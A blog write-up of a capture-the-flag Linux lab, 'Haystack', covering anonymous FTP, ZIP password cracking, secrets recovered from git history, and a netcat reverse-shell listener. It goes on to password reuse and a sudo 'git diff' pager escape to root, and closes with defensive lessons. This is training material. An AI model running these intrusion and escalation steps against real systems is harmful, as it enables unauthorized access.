---
layout: post
title: "HackSmarter: Haystack (Medium) - Walkthrough"
author: Suraj Sharma (sudosuraj)
date: 2026-12-01
categories: [writeups]
tags: [Linux, HackSmarter, OSCP+, Privilege Escalation]
image:
  path: /assets/img/headers/hacksmarter-haystack.png
  alt: HackSmarter Haystack
---
`
# About

Haystack is a Linux challenge lab from HackSmarter and is part of their OSCP-like collection. The machine is designed to test common OSCP skills, including network enumeration, credential discovery, source-code review, lateral movement, and privilege escalation.

The intended path does not rely on an unplanned kernel exploit. Instead, it rewards careful enumeration and following credentials across different services.

You can play the lab here: [HackSmarter Haystack](https://www.hacksmarter.org/courses/1574ceb8-4d9a-4177-8b4d-7a398e369552)

# Reconnaissance

I started by checking for live services with RustScan, then used Nmap for service and script enumeration.

```bash
rustscan -a 10.0.31.196 -- -sC -sV -oN nmap.txt
```

![RustScan results](/assets/img/posts/haystack/image-5.png)

The scan showed the following open ports:

```text
21/tcp   open  FTP       vsftpd 3.0.5
22/tcp   open  SSH       OpenSSH 10.2p1
80/tcp   open  HTTP      Apache 2.4.66
110/tcp  open  POP3      Dovecot
143/tcp  open  IMAP      Dovecot
993/tcp  open  IMAPS     Dovecot
995/tcp  open  POP3S     Dovecot
```

The host provides several likely entry points: anonymous FTP, a web application, SSH, and an exposed mail stack. I began with FTP because it exposed downloadable files without authentication.

## FTP Enumeration

Anonymous login was enabled.

```bash
ftp 10.0.31.196
```

The FTP directory contained a number of application and backup files:

```text
app.zip
backup.sh
blog.zip
joomla.sql
terraform.zip
```

I downloaded `app.zip` and checked its type.

```bash
ftp 10.0.31.196
cd /
get app.zip
exit

file app.zip
app.zip: Zip archive data, at least v5.1 to extract, compression method=AES Encrypted
```

The archive is encrypted, so the next step was to convert it into a format John the Ripper can process.

```bash
zip2john app.zip > app.hash
john --wordlist=/usr/share/wordlists/rockyou.txt app.hash
```

![Cracking the app.zip password](/assets/img/posts/haystack/image-6.png)

After obtaining the archive password, I extracted and enumerated the project.

```bash
7z x app.zip
cd app
ls -la
```

![Contents of the extracted application](/assets/img/posts/haystack/image-7.png)

## Source Code and Git Review

The extracted archive contained a React-style application along with its local environment file and Git repository.

The Git log showed two commits:

```text
f89b4ad - TODO: add a .gitignore
ee7e8b5 - initial commit
```

This is an important pattern to recognize. Even if a secret is removed from the latest commit, it may remain in Git history.

```bash
git log
git checkout ee7e8b5
```

I checked out the initial commit first and then removed the generated environment file after an overwrite conflict.

```bash
git checkout ee7e8b5
rm -rf .env.local
git checkout ee7e8b5
```

![Removing the tracked environment file before checking out an older commit](/assets/img/posts/haystack/image-10.png)

![Git history contains an older commit with secrets](/assets/img/posts/haystack/image-8.png)

After switching to the earlier commit, I inspected the environment file that had been tracked in the initial version.

```bash
cat .env.local
```

The file contained database credentials:

```text
# Environment variables required to connect the app with your Neo4j database
NEO4J_URI=10.0.0.1
NEO4J_USER=justin
NEO4J_PASSWORD=ArepasConQueso2026!
```

![Recovering credentials from the earlier Git commit](/assets/img/posts/haystack/image-9.png)

The `.gitignore` was added only in the newest commit, so the credential file was accidentally included in the initial commit and later remained in the repository history.

## Web and SSH Access

I tested the discovered password against the web service and SSH.

```text
Username: justin
Password: ArepasConQueso2026!
```

The credentials successfully authenticated to the web application and to SSH.

I used the web application to enumerate its available functionality and obtain a reverse shell for the `www-data` account.

```bash
nc -lvnp 4444
```

On the target, the resulting connection was:

```text
connect to 10.200.127.169 from 10.0.31.196
```

The shell started as `www-data`:

```bash
whoami
www-data

id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

There was no useful `sudo` path from this account, but enumerating `/home` revealed two local users:

```bash
www-data@lk-linux2:/home$ ls -la
drwxr-x--- 3 gilbert gilbert 4096
drwxr-xr-- 6 justin  justin 4096
```

Because the database credentials belonged to Justin, I tested password reuse locally with `su`.

```bash
su justin
Password: ArepasConQueso2026!

id
uid=1000(justin) gid=1000(justin) groups=1000(justin),4(adm),100(users)
```

This successfully moved the shell from `www-data` to `justin`.

# User Access

While continuing enumeration as Justin, I found the password for the next user, Gilbert:

```text
gilbert password: 1xXOneMoreCachapaXx1
```

I used SSH to switch to Gilbert directly.

```bash
ssh gilbert@10.0.31.196
```

After authenticating, the session was confirmed as Gilbert:

```text
gilbert@lk-linux2:~$
```

# Privilege Escalation

The next step was to inspect Gilbert's sudo permissions.

```bash
sudo -l
```

The output showed that Gilbert could run a single command as root:

```text
User gilbert may run the following commands on lk-linux2:
    (root) /usr/bin/git diff *
```

At first glance, `/usr/bin/git diff *` appears to allow only a read-only diff. However, Git can start an external pager, and if the pager is interactive, it can provide shell escape options. It may be possible to invoke this behavior through the less pager.

I ran the allowed command and used the less pager escape.

```bash
sudo /usr/bin/git diff /etc/passwd
```

The diff output was displayed through the pager. At the `less` prompt, typing `!bash` requested a shell command through the pager:

```text
!bash
root@lk-linux2:/home/gilbert#
```

The shell prompt changed to `root`, and the identity was verified:

```bash
id
uid=0(root) gid=0(root) groups=0(root)

cd /root
ls
root.txt
```

This completed the privilege escalation from Gilbert to root.

# Attack Chain Summary

The compromise followed a connected chain of exposed assets, credential reuse, and overly permissive privilege controls:

![Haystack attack chain](/assets/img/posts/haystack/attack-chain.svg)

# Lessons Learned

- FTP directories should not allow anonymous access to sensitive backups or source archives.
- ZIP passwords and application secrets do not provide strong protection if a wordlist can recover them.
- Secrets must be revoked and rotated when they are committed to Git, because deleting a file in a new commit does not remove it from history.
- `.env` files and local configuration files should never be stored in public repositories or downloadable backups.
- Password reuse should be prevented across database, web, SSH, and local accounts.
- Sudo rules should use the exact command arguments required for administration. Allowing a broad Git subcommand can expose pager and editor escapes.
- Privileged tools that launch external programs should be carefully sandboxed or restricted in `sudoers`.

Signing out.
